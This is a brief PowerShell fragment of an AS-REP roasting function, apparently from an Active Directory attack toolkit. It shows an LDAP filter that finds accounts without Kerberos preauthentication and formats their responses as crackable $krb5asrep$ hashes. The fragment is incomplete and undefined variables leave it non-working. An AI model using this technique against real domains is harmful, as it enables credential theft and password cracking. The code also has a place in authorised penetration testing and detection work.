function Invoke-ASREPRoast {
  $UserSearcher.filter = "(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))"
  $hash = "`$krb5asrep`$$UserName@$Domain:$Hash"
}
